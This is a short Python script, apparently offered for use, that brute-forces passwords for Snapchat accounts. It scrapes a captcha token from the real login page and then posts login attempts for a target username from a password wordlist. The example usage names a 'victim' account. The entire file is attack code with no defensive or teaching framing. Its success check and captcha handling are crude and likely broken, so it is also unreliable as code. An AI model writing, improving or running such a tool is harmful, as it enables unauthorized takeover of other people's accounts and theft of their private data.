
import requests
from bs4 import BeautifulSoup
import re

class SnapchatPasswordCracker:
    def __init__(self):
        self.session = requests.Session()
        self.base_url = "https://accounts.snapchat.com"
        
    def get_captcha_token(self):
        """Extract captcha token from Snapchat login page"""
        login_url = f"{self.base_url}/v2/login"
        response = self.session.get(login_url)
        soup = BeautifulSoup(response.text, 'html.parser')
        captcha_token = soup.find('input', {'name': 'captchaToken'})
        return captcha_token['value'] if captcha_token else None
    
    def crack_password(self, username, password_list):
        """Attempt to login with each password in the list"""
        login_url = f"{self.base_url}/v2/login"
        captcha_token = self.get_captcha_token()
        
        if not captcha_token:
            print("Failed to extract captcha token")
            return False
            
        results = []
        for password in password_list:
            data = {
                'username': username,
                'password': password,
                'captchaToken': captcha_token,
                'continue': '/accounts/sso?client_id=web-calling-corp--prod&referrer=https%3A%2F%2Fwww.snapchat.com%2Fweb%3Fref%3Dsign_in_sidebar'
            }
            
            response = self.session.post(login_url, data=data)
            if response.status_code == 200:
                results.append(password)
                
        return results

# Example usage
if __name__ == "__main__":
    cracker = SnapchatPasswordCracker()
    username = "victim@example.com"
    
    # Read passwords from file or use predefined list
    with open('passwords.txt', 'r') as f:
        password_list = [line.strip() for line in f]
    
    cracked = cracker.crack_password(username, password_list)
    print(f"Successfully cracked: {cracked}")